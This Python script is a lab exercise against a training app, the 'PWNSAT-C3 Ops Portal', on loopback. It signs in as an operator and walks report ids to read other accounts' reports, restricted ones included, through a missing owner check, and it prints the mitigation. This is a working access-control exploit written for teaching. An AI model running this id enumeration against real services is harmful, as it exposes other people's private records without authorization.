#!/usr/bin/env python3
"""Exercise 15: pass reports are fetched by id, and the owner is never checked.

Lab exercise against your own PWNSAT-C3 Ops Portal on loopback.

backend/ops_portal/station.py, report_detail(): the list is scoped to the
signed-in account, but opening one takes the id straight from the URL and
fetches that row. The owner is printed and never compared, so counting
through the ids walks into other people's reports -- including the ones the
administrator filed as restricted.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import urllib.parse
import urllib.request

LAB_DEFAULT = "http://127.0.0.1:8000"


def sign_in(target: str, user: str, password: str):
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": user, "password": password}).encode()
    client.open(f"{target}/ops/login", form, timeout=10).read()
    return client


def text_of(body: str) -> str:
    return html.unescape(re.sub(r"<[^>]+>", " ", body))


def own_reports(client, target: str) -> list[str]:
    with client.open(f"{target}/ops/reports", timeout=10) as response:
        body = response.read().decode("utf-8", "replace")
    return re.findall(r'/ops/reports/(\d+)', body)


def fetch(client, target: str, report_id: int):
    with client.open(f"{target}/ops/reports/{report_id}", timeout=10) as response:
        body = response.read().decode("utf-8", "replace")
    if "No such report" in body:
        return None
    owner = re.search(r"filed by ([a-z]+)", text_of(body))
    title = re.search(r"<h1>(.*?)</h1>", body, re.S)
    pre = re.search(r"<pre>(.*?)</pre>", body, re.S)
    return {
        "owner": owner.group(1) if owner else "?",
        "title": html.unescape(title.group(1)).strip() if title else "?",
        "body": html.unescape(pre.group(1)).strip() if pre else "",
    }


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT)
    parser.add_argument("--user", default="operator")
    parser.add_argument("--password", default="pwnsat")
    parser.add_argument("--range", default="1001-1010",
                        help="ids to walk, as first-last (default 1001-1010)")
    args = parser.parse_args()

    client = sign_in(args.target, args.user, args.password)
    mine = own_reports(client, args.target)
    print(f"[*] signed in as {args.user}; the portal lists {len(mine)} reports as mine: {', '.join(mine)}")

    first, last = (int(part) for part in args.range.split("-"))
    others = 0
    for report_id in range(first, last + 1):
        report = fetch(client, args.target, report_id)
        if report is None:
            continue
        mark = " " if str(report_id) in mine else "+"
        if mark == "+":
            others += 1
        print(f"  [{mark}] {report_id}  owner {report['owner']:<9} {report['title']}")
        if mark == "+":
            print(f"        {report['body'][:120]}")

    print()
    print(f"[+] {others} reports that belong to other accounts were readable")
    print("[*] mitigation: scope the query to the owner (WHERE id = ? AND owner = ?)")
    print("    or check the record's owner and the session's role before rendering.")
    print("    Unguessable ids are not a fix.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
